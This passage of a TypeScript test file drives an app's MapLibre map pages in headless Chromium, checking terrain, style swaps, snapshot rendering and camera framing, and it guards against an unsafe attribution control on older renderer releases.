/**
 * Scenario: the renderer every map draws with is bundled into the app as a
 * pinned script, outside npm, so no advisory or dependency update reaches it,
 * and a bump that throws inside the page leaves every map blank with nothing
 * failing the build.
 *
 * Expected behaviour: each of the two pages, built as the app builds it,
 * draws in a real browser, takes terrain on and off, swaps its style and takes
 * terrain again on the new one, with no map error and no uncaught page error.
 * A renderer whose `setTerrain` throws fails the same run. While the renderer
 * is below the release that sanitises attribution HTML safely, no page mounts
 * an attribution control.
 *
 * Runs with `npm run test:map-pages`, which needs a Chromium.
 */

import type { MapTerrainSpec } from '@/features/maps/lib/htmlBuilders/mapSurface';
import { buildActivityTerrain, buildSubjectTerrain } from '@/features/maps/lib/terrainSpec';
import { atTerrainPose, resolveTerrain3D } from '@/features/maps/lib/cameraAngle';
import type { TerrainCamera } from '@/features/maps/lib/cameraAngle';
import { terrainOpeningCamera } from '@/features/maps/lib/cameraPadding';
import { Platform } from 'react-native';

import { MAPLIBRE_GL_VERSION } from '@/features/maps/assets/maplibreRenderer.generated';
import {
  buildApplyScript,
  buildMapSurfaceHtml,
  buildSettleInsetScript,
  buildRenderSnapshotScript,
  buildSetStyleScript,
  buildSnapshotWorkerHtml,
  resolveStyleForWebView,
} from '@/features/maps/lib/htmlBuilders';
import type { MapSurfaceSpec, SnapshotRequest } from '@/features/maps/lib/htmlBuilders';
import { terrain3DSource } from '@/features/maps/components/mapStyles';
import type { MapStyleType } from '@/features/maps/components/mapStyles';
import {
  prMarkerIconImage,
  shiningTrophyIcon,
  shiningTrophyIconId,
  trophyIcon,
  trophyIconId,
} from '@/features/maps/lib/mapIcons';
import { mapPageBaseUrl } from '@/features/maps/lib/tileTransport';
import { findChromium, launchChromium } from '@/__tests__/__shared__/headlessMapPage';
import type { Chromium, MapPage } from '@/__tests__/__shared__/headlessMapPage';

const PAGE_TIMEOUT_MS = 240_000;

/** The first release whose attribution control sanitises its HTML safely. */
const ATTRIBUTION_SAFE_FROM = '6.4.1';

const STYLES: MapStyleType[] = ['light', 'dark', 'satellite'];

const ROUTE: [number, number][] = [
  [7.65, 45.97],
  [7.66, 45.975],
  [7.67, 45.978],
  [7.68, 45.98],
];

function below(version: string, floor: string): boolean {
  const a = version.split('.').map(Number);
  const b = floor.split('.').map(Number);
  for (let i = 0; i < 3; i++) {
    if (a[i] !== b[i]) return a[i] < b[i];
  }
  return false;
}

/** Every TileJSON url a page's styles name, so the stand-in network can answer it. */
function tileJsonUrls(): string[] {
  const urls = new Set<string>();
  for (const style of STYLES) {
    const resolved = resolveStyleForWebView(style);
    const sources = (resolved.inline as { sources?: Record<string, { url?: string }> }).sources;
    for (const source of Object.values(sources ?? {})) {
      if (typeof source.url === 'string') urls.add(source.url);
    }
  }
  return [...urls];
}

/**
 * In-page helpers: wait for a map to be built and loaded, and wait for it to
 * settle, which is `idle` after a repaint and so means every requested tile
 * has drawn.
 */
const HELPERS = `
  window.__waitForMap = function(timeoutMs) {
    return new Promise(function(resolve, reject) {
      var started = Date.now();
      (function poll() {
        if (window.map && window.map.loaded()) return resolve();
        if (Date.now() - started > timeoutMs) return reject(new Error('the map never loaded'));
        setTimeout(poll, 50);
      })();
    });
  };
  window.__settle = function(label) {
    return new Promise(function(resolve, reject) {
      var timer = setTimeout(function() { reject(new Error(label + ': the map never settled')); }, 60000);
      window.map.once('idle', function() { clearTimeout(timer); resolve(); });
      window.map.triggerRepaint();
    });
  };
  // A frame drawn at once, as one may land between a swap and the new style
  // loading. Left to timing, a run passes or fails on whether one did.
  window.__frameNow = function() {
    if (window.map) window.map.redraw();
    return true;
  };
  window.__terrainOn = function(source, label) {
    if (!window.map.getSource('terrain')) window.map.addSource('terrain', source);
    window.map.setTerrain({ source: 'terrain', exaggeration: 1.5 });
    return window.__settle(label);
  };
  true;
`;

async function waitForPosted(
  page: MapPage,
  match: (message: Record<string, unknown>) => boolean,
  label: string
): Promise<Record<string, unknown>> {
  const deadline = Date.now() + 60_000;
  while (Date.now() < deadline) {
    const found = ((await page.posted()) as Record<string, unknown>[]).find(
      (message) => typeof message === 'object' && match(message)
    );
    if (found) return found;
    await new Promise((resolve) => setTimeout(resolve, 100));
  }
  throw new Error(`${label}: no reply from the page`);
}

/** Takes terrain on and off, then for each style swaps to it and takes terrain on it. */
async function driveInteractivePage(page: MapPage, swap: (style: MapStyleType) => string) {
  const dem = JSON.stringify(terrain3DSource());
  await page.evaluate('window.__waitForMap(30000)');
  await page.evaluate(`window.__settle('first draw')`);
  await page.evaluate(`window.__terrainOn(${dem}, 'terrain on')`);
  await page.evaluate(`window.map.setTerrain(null); window.__settle('terrain off')`);
  for (const style of STYLES) {
    await page.evaluate(`${swap(style)}; window.__frameNow()`);
    await page.evaluate(`window.__settle('swap to ${style}')`);
    await page.evaluate(`window.__terrainOn(${dem}, 'terrain on ${style}')`);
  }
}

interface PageUnderTest {
  name: string;
  html: () => string;
  drive: (page: MapPage) => Promise<void>;
}

const PAGES: PageUnderTest[] = [
  {
    name: 'map surface',
    html: () =>
      buildMapSurfaceHtml({
        style: 'light',
        camera: { center: [7.66, 45.976], zoom: 12 },
        interaction: { scroll: true, zoom: true, rotate: true, pitch: true },
        devicePixelRatio: 1,
        reduceMotion: false,
        regionChangeThrottleMs: 100,
      }),
    drive: (page) => driveInteractivePage(page, (style) => buildSetStyleScript(style)),
  },
  {
    name: 'snapshot worker',
    html: () => buildSnapshotWorkerHtml(0),
    drive: async (page) => {
      await page.evaluate('window.__waitForMap(30000)');
      let gen = 0;
      for (const mapStyle of STYLES) {
        for (const flat of [false, true]) {
          gen++;
          const request: SnapshotRequest = {
            activityId: `ride-${gen}`,
            coordinates: ROUTE,
            camera: { center: [7.665, 45.975], zoom: 12, bearing: 30, pitch: flat ? 0 : 60 },
            mapStyle,
            flat,
          };
          await page.evaluate(`${buildRenderSnapshotScript(request, 0, gen)}; window.__frameNow()`);
          const reply = await waitForPosted(
            page,
            (message) =>
              message.gen === gen &&
              (message.type === 'snapshot' || message.type === 'snapshotError'),
            `render ${gen}`
          );
          if (reply.type !== 'snapshot') {
            throw new Error(`render ${gen} (${mapStyle}, flat ${flat}): ${String(reply.error)}`);
          }
        }
      }
    },
  },
];

/** A ride drawn on the surface page, which every terrain change must leave in place. */
const RIDE_SPEC: MapSurfaceSpec = {
  sources: {
    ride: {
      kind: 'geojson',
      data: {
        type: 'Feature',
        properties: {},
        geometry: { type: 'LineString', coordinates: ROUTE },
      },
    },
  },
  layers: [
    {
      id: 'ride-line',
      type: 'line',
      source: 'ride',
      paint: { 'line-color': '#e4572e', 'line-width': 4 },
    },
  ],
  interactiveLayers: ['ride-line'],
};

const STUB_PICK_ANY = `
  window.__picks = [];
  window._pickUnhiddenCamera = function(map, camera) {
    window.__picks.push(1);
    return { center: camera.center, zoom: camera.zoom, bearing: 180, pitch: camera.pitch };
  };
  true;
`;

const TILTED = { exaggeration: 1.5, pitch: 60 };

/** A surface page opened flat, as `MapSurface` opens it, pitch and rotate gestures off. */
const flatSurfaceHtml = () =>
  buildMapSurfaceHtml({
    style: 'light',
    camera: { center: [7.66, 45.976], zoom: 12 },
    interaction: { scroll: true, zoom: true, rotate: false, pitch: false },
    devicePixelRatio: 1,
    reduceMotion: false,
    regionChangeThrottleMs: 100,
  });

interface SurfaceTerrainState {
  terrain: boolean;
  hillshade: boolean;
  hillshadeBelowRide: boolean;
  ride: boolean;
  rideSource: boolean;
  pitch: number;
  touchPitch: boolean;
  dragRotate: boolean;
}

const SURFACE_STATE = `(function() {
  var map = window.map;
  var ids = map.getStyle().layers.map(function(layer) { return layer.id; });
  return {
    terrain: !!map.getTerrain(),
    hillshade: !!map.getLayer('hillshading'),
    hillshadeBelowRide: ids.indexOf('hillshading') >= 0 && ids.indexOf('hillshading') < ids.indexOf('ride-line'),
    ride: !!map.getLayer('ride-line'),
    rideSource: !!map.getSource('ride'),
    pitch: map.getPitch(),
    touchPitch: map.touchPitch.isEnabled(),
    dragRotate: map.dragRotate.isEnabled(),
  };
})()`;

/** Whether a request is for the DEM the surface page's terrain draws from. */
function isDemRequest(url: string): boolean {
  const template = terrain3DSource().tiles[0];
  return url.startsWith(template.slice(0, template.indexOf('{z}')));
}

async function openSurface(
  browser: Chromium,
  failing?: (url: string) => boolean,
  spec: MapSurfaceSpec = RIDE_SPEC
) {
  const page = await browser.open({
    html: flatSurfaceHtml(),
    url: mapPageBaseUrl(),
    tileJsonUrls: tileJsonUrls(),
    failing,
  });
  await page.evaluate(HELPERS);
  await page.evaluate('window.__waitForMap(30000)');
  await page.evaluate(`window.__settle('first draw')`);
  await page.evaluate(buildApplyScript(spec));
  await page.evaluate(`window.__settle('ride drawn')`);
  return page;
}

/** Every failure one page raises: map errors, uncaught page errors and a drive that threw. */
async function smoke(
  browser: Chromium,
  target: PageUnderTest,
  afterRenderer?: string
): Promise<{ failures: string[]; attributionControls: number }> {
  const page = await browser.open({
    html: target.html(),
    url: mapPageBaseUrl(),
    tileJsonUrls: tileJsonUrls(),
    afterRenderer,
  });
  const failures: string[] = [];
  try {
    await page.evaluate(HELPERS);
    await target.drive(page);
  } catch (error) {
    failures.push(`drive: ${(error as Error).message}`);
  }
  const attributionControls = await page
    .evaluate<number>("document.querySelectorAll('.maplibregl-ctrl-attrib').length")
    .catch(() => -1);
  failures.push(...page.errors());
  await page.close();
  return { failures, attributionControls };
}

const chromium = findChromium();

describe('the map pages in a headless Chromium', () => {
  let browser: Chromium;

  beforeAll(async () => {
    Object.defineProperty(Platform, 'OS', { value: 'android', configurable: true });
    if (!chromium) {
      throw new Error('No Chromium found. Install one or point CHROME_PATH at it.');
    }
    browser = await launchChromium(chromium);
  }, PAGE_TIMEOUT_MS);

  afterAll(async () => {
    Object.defineProperty(Platform, 'OS', { value: 'ios', configurable: true });
    await browser?.close();
  });

  it.each(PAGES.map((target) => [target.name, target] as const))(
    '%s draws, takes terrain and swaps style with no map or page error',
    async (_name, target) => {
      const { failures, attributionControls } = await smoke(browser, target);

      expect(failures).toEqual([]);
      if (below(MAPLIBRE_GL_VERSION, ATTRIBUTION_SAFE_FROM)) {
        expect(attributionControls).toBe(0);
      }
    },
    PAGE_TIMEOUT_MS
  );

  it(
    'the map surface takes terrain from its patch, keeps it across a swap and drops it',
    async () => {
      const page = await openSurface(browser);
      const states: Record<string, SurfaceTerrainState> = {};
      try {
        await page.evaluate(buildApplyScript({ terrain: TILTED }));
        await page.evaluate(`window.__settle('terrain on')`);
        states.on = await page.evaluate<SurfaceTerrainState>(SURFACE_STATE);

        await page.evaluate(`${buildSetStyleScript('dark')}; window.__frameNow()`);
        await page.evaluate(`window.__settle('swap to dark')`);
        states.dark = await page.evaluate<SurfaceTerrainState>(SURFACE_STATE);

        await page.evaluate(`${buildSetStyleScript('satellite')}; window.__frameNow()`);
        await page.evaluate(`window.__settle('swap to satellite')`);
        states.satellite = await page.evaluate<SurfaceTerrainState>(SURFACE_STATE);

        await page.evaluate(`${buildSetStyleScript('light')}; window.__frameNow()`);
        await page.evaluate(`window.__settle('swap to light')`);
        await page.evaluate(buildApplyScript({ terrain: null }));
        await page.evaluate(`window.__settle('terrain off')`);
        states.off = await page.evaluate<SurfaceTerrainState>(SURFACE_STATE);
      } finally {
        await page.close();
      }

      expect(states.on).toMatchObject({
        terrain: true,
        hillshade: true,
        hillshadeBelowRide: true,
        ride: true,
        touchPitch: true,
        dragRotate: true,
      });
      expect(states.on.pitch).toBeGreaterThan(0);
      expect(states.dark).toMatchObject({
        terrain: true,
        hillshade: true,
        hillshadeBelowRide: true,
        ride: true,
        rideSource: true,
      });
      expect(states.dark.pitch).toBeGreaterThan(0);
      // Satellite imagery carries its own relief, so it takes no shading.
      expect(states.satellite).toMatchObject({
        terrain: true,
        hillshade: false,
        ride: true,
        rideSource: true,
      });
      expect(states.off).toMatchObject({
        terrain: false,
        hillshade: false,
        ride: true,
        pitch: 0,
        touchPitch: false,
        dragRotate: false,
      });
      expect(page.errors()).toEqual([]);
    },
    PAGE_TIMEOUT_MS
  );

  describe('the sight lines a 3D camera is chosen by', () => {
    // The renderer's terrain query works out every tile covering the view on each call to choose
    // the zoom it reads at, so the sight lines read the DEM at the zoom one query chose. That
    // reaches past the renderer's public surface, so a bump that changes it fails here rather than
    // choosing cameras from wrong heights or at the old cost.
    it(
      'reads the heights the terrain query answers, working out the covering tiles once',
      async () => {
        const page = await openSurface(browser);
        try {
          await page.evaluate(
            `window.__terrainOn(${JSON.stringify(terrain3DSource())}, 'terrain on')`
          );
          const read = await page.evaluate<{ sight: number[]; query: number[]; coverings: number }>(
            `(function() {
              var map = window.map;
              var coords = ${JSON.stringify(ROUTE)};
              var terrain = map.terrain;
              var cover = terrain.getElevationForLngLat;
              var coverings = 0;
              terrain.getElevationForLngLat = function() {
                coverings++;
                return cover.apply(terrain, arguments);
              };
              var sight;
              try {
                var c = map.getCenter();
                var camera = { center: [c.lng, c.lat], zoom: map.getZoom(), bearing: 0, pitch: 60 };
                sight = window._veloqRouteSight(map, coords[0], coords);
                sight.hidden(camera);
                sight.hidden(Object.assign({}, camera, { bearing: 180 }));
              } finally {
                delete terrain.getElevationForLngLat;
              }
              return {
                sight: coords.map(function(p) { return sight.height(p[0], p[1]); }),
                query: coords.map(function(p) { return map.queryTerrainElevation(p); }),
                coverings: coverings,
              };
            })()`
          );

          expect(read.coverings).toBe(1);
          expect(read.query.every((h) => typeof h === 'number' && h !== 0)).toBe(true);
          expect(read.sight).toEqual(read.query);
          expect(page.errors()).toEqual([]);
        } finally {
          await page.close();
        }
      },
      PAGE_TIMEOUT_MS
    );
  });

  describe('the opening camera over terrain', () => {
    // The pick is replaced by one that records its call and answers with a turned camera,
    // so the page's decision to ask, and what it does with the answer, is what is measured.
    const STUB_PICK = `
      window.__picks = [];
      window._pickUnhiddenCamera = function(map, camera, coords, spans) {
        window.__picks.push({ coords: coords.length, spans: spans });
        return { center: camera.center, zoom: camera.zoom, bearing: 180, pitch: camera.pitch };
      };
      true;
    `;

    async function terrainOn(terrain: Partial<MapTerrainSpec>) {
      const page = await openSurface(browser);
      try {
        await page.evaluate(STUB_PICK);
        await page.evaluate(buildApplyScript({ terrain: { ...TILTED, ...terrain } }));
        await page.evaluate(`window.__settle('terrain on')`);
        await page.evaluate(`window.__settle('camera turned')`);
        return {
          bearing: await page.evaluate<number>('window.map.getBearing()'),
          picks: await page.evaluate<{ coords: number; spans: number[] }[]>('window.__picks'),
        };
      } finally {
        await page.close();
      }
    }

    it(
      'turns to the camera the pick chooses when the terrain has a subject line',
      async () => {
        const { bearing, picks } = await terrainOn(buildSubjectTerrain({ subjectSource: 'ride' }));

        expect(picks).toHaveLength(1);
        expect(picks[0].coords).toBe(ROUTE.length);
        expect(bearing).toBeCloseTo(180, 0);
      },
      PAGE_TIMEOUT_MS
    );

    it(
      'asks for a pick when the subject line is a URL the page has not read',
      async () => {
        const url = `data:application/json,${encodeURIComponent(
          JSON.stringify({
            type: 'Feature',
            properties: {},
            geometry: { type: 'LineString', coordinates: ROUTE },
          })
        )}`;
        const urlSpec: MapSurfaceSpec = {
          ...RIDE_SPEC,
          sources: { ride: { kind: 'geojson', data: url } },
        };
        const page = await openSurface(browser, undefined, urlSpec);
        try {
          await page.evaluate(STUB_PICK);
          await page.evaluate(
            buildApplyScript({
              terrain: {
                ...TILTED,
                ...buildSubjectTerrain({ subjectSource: 'ride', subjectPoints: ROUTE }),
              },
            })
          );
          await page.evaluate(`window.__settle('terrain on')`);
          await page.evaluate(`window.__settle('camera turned')`);
          const picks = await page.evaluate<{ coords: number }[]>('window.__picks');
          expect(picks).toHaveLength(1);
          expect(picks[0].coords).toBe(ROUTE.length);
          expect(await page.evaluate<number>('window.map.getBearing()')).toBeCloseTo(180, 0);
        } finally {
          await page.close();
        }
      },
      PAGE_TIMEOUT_MS
    );

    it(
      'checks a second subject handed to a page that already shows terrain',
      async () => {
        const other: [number, number][] = ROUTE.map(([lng, lat]) => [lng + 0.02, lat + 0.01]);
        const page = await openSurface(browser);
        try {
          await page.evaluate(STUB_PICK);
          await page.evaluate(
            buildApplyScript({
              terrain: { ...TILTED, ...buildSubjectTerrain({ subjectSource: 'ride' }) },
            })
          );
          await page.evaluate(`window.__settle('terrain on')`);
          await page.evaluate(`window.__settle('camera turned')`);
          await page.evaluate(
            buildApplyScript({
              terrain: {
                ...TILTED,
                ...buildSubjectTerrain({ subjectSource: 'ride', subjectPoints: other }),
              },
            })
          );
          await page.evaluate(`window.__settle('second subject')`);
          await page.evaluate(`window.__settle('second camera turned')`);
          const picks = await page.evaluate<unknown[]>('window.__picks');
          expect(picks).toHaveLength(2);
        } finally {
          await page.close();
        }
      },
      PAGE_TIMEOUT_MS
    );

    it(
      'refits the turned camera so a tall route stays inside the frame',
      async () => {
        const tall: [number, number][] = [
          [7.66, 45.9],
          [7.665, 45.95],
          [7.67, 46.0],
          [7.665, 46.05],
          [7.66, 46.1],
        ];
        const tallSpec: MapSurfaceSpec = {
          ...RIDE_SPEC,
          sources: {
            ride: {
              kind: 'geojson',
              data: {
                type: 'Feature',
                properties: {},
                geometry: { type: 'LineString', coordinates: tall },
              },
            },
          },
        };
        const page = await openSurface(browser, undefined, tallSpec);
        try {
          await page.evaluate(`
            window._pickUnhiddenCamera = function(map, camera, coords, spans, fit) {
              var turned = { center: camera.center, zoom: camera.zoom, bearing: 90, pitch: camera.pitch };
              return fit ? fit(turned) : turned;
            };
            true;
          `);
          await page.evaluate(
            buildApplyScript({
              terrain: { ...TILTED, ...buildSubjectTerrain({ subjectSource: 'ride' }) },
            })
          );
          await page.evaluate(`window.__settle('terrain on')`);
          await page.evaluate(`window.__settle('camera turned')`);
          await page.evaluate(`window.__settle('camera refitted')`);
          const outside = await page.evaluate<number>(`(function() {
            var box = window.map.getContainer();
            var coords = ${JSON.stringify(tall)};
            var out = 0;
            coords.forEach(function(c) {
              var p = window.map.project(c);
              if (p.x < -1 || p.y < -1 || p.x > box.clientWidth + 1 || p.y > box.clientHeight + 1) out++;
            });
            return out;
          })()`);
          expect(outside).toBe(0);
          expect(await page.evaluate<number>('window.map.getBearing()')).toBeCloseTo(90, 0);
        } finally {
          await page.close();
        }
      },
      PAGE_TIMEOUT_MS
    );

    it(
      'keeps the opening bearing when the camera is pinned',
      async () => {
        const { bearing, picks } = await terrainOn(
          buildSubjectTerrain({ subjectSource: 'ride', pinned: true })
        );

        expect(picks).toEqual([]);
        expect(bearing).toBe(0);
      },
      PAGE_TIMEOUT_MS
    );

    it(
      'never asks for a pick when the terrain names no subject',
      async () => {
        const { bearing, picks } = await terrainOn({});

        expect(picks).toEqual([]);
        expect(bearing).toBe(0);
      },
      PAGE_TIMEOUT_MS
    );
  });

  describe('the angle a feed card is drawn at', () => {
    /**
     * Scenario: the engine keeps one 3D angle per activity. The feed card's drape and the
     * activity's map each used to choose their own, so a ridge run's card faced one way and its
     * page another.
     *
     * Expected behaviour: the card's render posts the stored angle, the page opens on the same
     * bearing and pitch and asks for no turn, and a sheet move on the untouched page changes
     * neither.
     */
    const POSE = { bearing: 130, pitch: 35 };
    const FRAME = { top: 60, right: 40, bottom: 40, left: 40 };
    const RAISED = { top: 60, right: 40, bottom: 160, left: 40 };
    const BOUNDS = { sw: [7.65, 45.97] as [number, number], ne: [7.68, 45.98] as [number, number] };
    const verdictAt = (pose: { bearing: number; pitch: number }) =>
      atTerrainPose(
        resolveTerrain3D({
          mode: 'always',
          coordinates: ROUTE,
          altitude: [400, 700, 1000, 1300],
          gain: NaN,
          distance: NaN,
          override: null,
        }),
        pose
      );
    /** The angle stored for the panel class, which a tall window with the side panel draws at. */
    const PANEL_POSE = { bearing: 40, pitch: 50 };
    const ANGLE = `({ bearing: window.map.getBearing(), pitch: window.map.getPitch() })`;

    async function drawCard(pose = POSE): Promise<Record<string, unknown>> {
      const verdict = verdictAt(pose);
      const camera = verdict.camera as TerrainCamera;
      const worker = await browser.open({
        html: buildSnapshotWorkerHtml(0),
        url: mapPageBaseUrl(),
        tileJsonUrls: tileJsonUrls(),
      });
      try {
        await worker.evaluate(HELPERS);
        await worker.evaluate('window.__waitForMap(30000)');
        const request: SnapshotRequest = {
          activityId: 'ridge-run',
          coordinates: ROUTE,
          camera,
          fitInset: FRAME,
          cameraPinned: verdict.pinned,
          mapStyle: 'light',
        };
        await worker.evaluate(`${buildRenderSnapshotScript(request, 0, 1)}; window.__frameNow()`);
        return await waitForPosted(
          worker,
          (message) =>
            message.gen === 1 && (message.type === 'snapshot' || message.type === 'snapshotError'),
          'card render'
        );
      } finally {
        await worker.close();
      }
    }

    async function openActivityPage(
      pose = POSE,
      window = { width: 400, height: 800 }
    ): Promise<MapPage> {
      const verdict = verdictAt(pose);
      const camera = verdict.camera as TerrainCamera;
      const html = buildMapSurfaceHtml({
        style: 'light',
        camera: terrainOpeningCamera(camera, FRAME, { bounds: BOUNDS, ...window }, verdict.pinned),
        interaction: { scroll: true, zoom: true, rotate: true, pitch: true },
        devicePixelRatio: 1,
        reduceMotion: false,
        regionChangeThrottleMs: 100,
      });
      const page = await browser.open({
        html,
        url: mapPageBaseUrl(),
        tileJsonUrls: tileJsonUrls(),
      });
      await page.evaluate(HELPERS);
      await page.evaluate('window.__waitForMap(30000)');
      await page.evaluate(`window.__settle('first draw')`);
      await page.evaluate(buildApplyScript(RIDE_SPEC));
      await page.evaluate(STUB_PICK_ANY);
      await page.evaluate(
        buildApplyScript({
          terrain: buildActivityTerrain({
            subjectPoints: ROUTE,
            pitch: camera.pitch,
            pinned: verdict.pinned,
          }),
        })
      );
      await page.evaluate(`window.__settle('terrain on')`);
      await page.evaluate(`window.__settle('refitted')`);
      return page;
    }

    it(
      'draws the card and opens the page at one bearing and pitch',
      async () => {
        const drawn = await drawCard();
        expect(drawn.type).toBe('snapshot');
        expect(drawn.bearing as number).toBeCloseTo(POSE.bearing, 3);
        expect(drawn.pitch as number).toBeCloseTo(POSE.pitch, 3);

        const page = await openActivityPage();
        try {
          const opened = await page.evaluate<{ bearing: number; pitch: number }>(ANGLE);
          expect(opened.bearing).toBeCloseTo(drawn.bearing as number, 3);
          expect(opened.pitch).toBeCloseTo(drawn.pitch as number, 3);
          expect(await page.evaluate<number>('window.__picks.length')).toBe(0);
          expect(page.errors()).toEqual([]);
        } finally {
          await page.close();
        }
      },
      PAGE_TIMEOUT_MS
    );

    it(
      'draws the card and opens the page at the panel angle in a tall window with the side panel',
      async () => {
        const drawn = await drawCard(PANEL_POSE);
        expect(drawn.type).toBe('snapshot');
        expect(drawn.bearing as number).toBeCloseTo(PANEL_POSE.bearing, 3);
        expect(drawn.pitch as number).toBeCloseTo(PANEL_POSE.pitch, 3);

        const page = await openActivityPage(PANEL_POSE, { width: 800, height: 1280 });
        try {
          const opened = await page.evaluate<{ bearing: number; pitch: number }>(ANGLE);
          expect(opened.bearing).toBeCloseTo(drawn.bearing as number, 3);
          expect(opened.pitch).toBeCloseTo(drawn.pitch as number, 3);
          expect(page.errors()).toEqual([]);
        } finally {
          await page.close();
        }
      },
      PAGE_TIMEOUT_MS
    );

    it(
      'keeps the bearing and pitch through a sheet move on a page nobody touched',
      async () => {
        const page = await openActivityPage();
        try {
          await page.evaluate(buildSettleInsetScript({ kind: 'refit', padding: RAISED }, 0));
          await page.evaluate(`window.__settle('sheet moved')`);
          const moved = await page.evaluate<{ bearing: number; pitch: number }>(ANGLE);
          expect(moved.bearing).toBeCloseTo(POSE.bearing, 3);
          expect(moved.pitch).toBeCloseTo(POSE.pitch, 3);
        } finally {
          await page.close();
        }
      },
      PAGE_TIMEOUT_MS
    );
  });

  describe('the refit after terrain arrives', () => {
    const BOUNDS = { sw: [7.6, 45.93] as [number, number], ne: [7.72, 46.02] as [number, number] };
    const FRAME = { top: 60, right: 40, bottom: 40, left: 40 };
    const COUNT_FITS = `
      window.__fits = 0;
      var inner = window._veloqFitInset;
      window._veloqFitInset = function() { window.__fits++; return inner.apply(this, arguments); };
      true;
    `;

    async function openOnBounds(pinned: boolean) {
      const html = buildMapSurfaceHtml({
        style: 'light',
        camera: { bounds: BOUNDS, padding: FRAME, padCamera: true, pinned },
        interaction: { scroll: true, zoom: true, rotate: false, pitch: false },
        devicePixelRatio: 1,
        reduceMotion: false,
        regionChangeThrottleMs: 100,
      });
      const page = await browser.open({
        html,
        url: mapPageBaseUrl(),
        tileJsonUrls: tileJsonUrls(),
      });
      await page.evaluate(HELPERS);
      await page.evaluate('window.__waitForMap(30000)');
      await page.evaluate(`window.__settle('first draw')`);
      await page.evaluate(COUNT_FITS);
      return page;
    }

    async function terrainArrives(page: MapPage, gesture: boolean) {
      await page.evaluate(buildApplyScript({ terrain: TILTED }));
      if (gesture) {
        await page.evaluate(`window.map.fire('movestart', { originalEvent: {} }); true;`);
      }
      await page.evaluate(`window.__settle('terrain on')`);
      await page.evaluate(`window.__settle('refitted')`);
    }

    it(
      'fits the opening bounds into the frame once terrain has tilted the camera',
      async () => {
        const page = await openOnBounds(false);
        try {
          await terrainArrives(page, false);
          expect(await page.evaluate<number>('window.__fits')).toBeGreaterThan(0);
          const outside = await page.evaluate<number>(`(function() {
            var box = window.map.getContainer();
            var b = window._routeBounds;
            var corners = [[b[0][0], b[0][1]], [b[1][0], b[0][1]], [b[1][0], b[1][1]], [b[0][0], b[1][1]]];
            return corners.filter(function(c) {
              var p = window.map.project(c);
              return p.x < ${FRAME.left} - 1 || p.x > box.clientWidth - ${FRAME.right} + 1
                || p.y < ${FRAME.top} - 1 || p.y > box.clientHeight - ${FRAME.bottom} + 1;
            }).length;
          })()`);
          expect(outside).toBe(0);
        } finally {
          await page.close();
        }
      },
      PAGE_TIMEOUT_MS
    );

    it(
      'keeps the camera a pan before the first idle left',
      async () => {
        const page = await openOnBounds(false);
        try {
          await terrainArrives(page, true);
          expect(await page.evaluate<number>('window.__fits')).toBe(0);
        } finally {
          await page.close();
        }
      },
      PAGE_TIMEOUT_MS
    );

    it(
      'leaves a pinned camera where it was restored',
      async () => {
        const page = await openOnBounds(true);
        try {
          await terrainArrives(page, false);
          expect(await page.evaluate<number>('window.__fits')).toBe(0);
        } finally {
          await page.close();
        }
      },
      PAGE_TIMEOUT_MS
    );
  });

  describe('a page opened at a centre and zoom with a frame', () => {
    const BOUNDS = { sw: [7.65, 45.97] as [number, number], ne: [7.68, 45.98] as [number, number] };
    const FRAME = { top: 60, right: 40, bottom: 40, left: 40 };
    const RAISED = { top: 60, right: 40, bottom: 160, left: 40 };

    async function openRestored() {
      const html = buildMapSurfaceHtml({
        style: 'light',
        camera: {
          center: [7.665, 45.975],
          zoom: 13,
          padding: FRAME,
          padCamera: true,
          subjectBounds: BOUNDS,
          pinned: true,
        },
        interaction: { scroll: true, zoom: true, rotate: false, pitch: false },
        devicePixelRatio: 1,
        reduceMotion: false,
        regionChangeThrottleMs: 100,
      });
      const page = await browser.open({
        html,
        url: mapPageBaseUrl(),
        tileJsonUrls: tileJsonUrls(),
      });
      await page.evaluate(HELPERS);
      await page.evaluate('window.__waitForMap(30000)');
      await page.evaluate(`window.__settle('first draw')`);
      return page;
    }

    it(
      'refits every corner of the subject into the frame a sheet settle leaves',
      async () => {
        const page = await openRestored();
        try {
          await page.evaluate(buildSettleInsetScript({ kind: 'refit', padding: RAISED }, 0));
          await page.evaluate(`window.__settle('refit')`);
          const corners = await page.evaluate<{ x: number; y: number }[]>(`(function() {
            var b = window._routeBounds;
            return [[b[0][0], b[0][1]], [b[1][0], b[0][1]], [b[1][0], b[1][1]], [b[0][0], b[1][1]]]
              .map(function(c) { var p = window.map.project(c); return { x: p.x, y: p.y }; });
          })()`);
          const size = await page.evaluate<{ w: number; h: number }>(
            `({ w: window.map.getContainer().clientWidth, h: window.map.getContainer().clientHeight })`
          );
          for (const c of corners) {
            expect(c.x).toBeGreaterThanOrEqual(RAISED.left - 1);
            expect(c.x).toBeLessThanOrEqual(size.w - RAISED.right + 1);
            expect(c.y).toBeGreaterThanOrEqual(RAISED.top - 1);
            expect(c.y).toBeLessThanOrEqual(size.h - RAISED.bottom + 1);
          }
        } finally {
          await page.close();
        }
      },
      PAGE_TIMEOUT_MS
    );

    it(
      'keeps the opening bearing over terrain because the camera is pinned',
      async () => {
        const page = await openRestored();
        try {
          await page.evaluate(buildApplyScript(RIDE_SPEC));
          await page.evaluate(STUB_PICK_ANY);
          await page.evaluate(
            buildApplyScript({
              terrain: { ...TILTED, ...buildSubjectTerrain({ subjectSource: 'ride' }) },
            })
          );
          await page.evaluate(`window.__settle('terrain on')`);
          expect(await page.evaluate<number>('window.__picks.length')).toBe(0);
        } finally {
          await page.close();
        }
      },
      PAGE_TIMEOUT_MS
    );
  });

  it(
    'the map surface reports a page with no elevation tiles',
    async () => {
      const page = await openSurface(browser, isDemRequest);
      let report: Record<string, unknown>;
      try {
        await page.evaluate(buildApplyScript({ terrain: TILTED }));
        report = await waitForPosted(
          page,
          (message) => message.type === 'terrainUnavailable',
          'no elevation tiles'
        );
      } finally {
        await page.close();
      }

      expect(String(report.reason)).toContain('none delivered');
      // The failed DEM requests are the only errors the page raised.
      expect(page.errors().filter((error) => !error.includes('[terrain]'))).toEqual([]);
    },
    PAGE_TIMEOUT_MS
  );

  it.each([false, true])(
    'draws the PR trophy page-side for dark=%s and renders a feature on its layer',
    async (isDark) => {
      const id = trophyIconId(isDark);
      const page = await openSurface(browser, undefined, {
        images: [trophyIcon(isDark)],
        sources: {
          pr: {
            kind: 'geojson',
            data: {
              type: 'Feature',
              properties: {},
              geometry: { type: 'Point', coordinates: ROUTE[1] },
            },
          },
        },
        layers: [
          {
            id: 'pr-icon',
            type: 'symbol',
            source: 'pr',
            layout: {
              'icon-image': id,
              'icon-size': 0.6,
              'icon-allow-overlap': true,
              'icon-ignore-placement': true,
            },
          },
        ],
      });
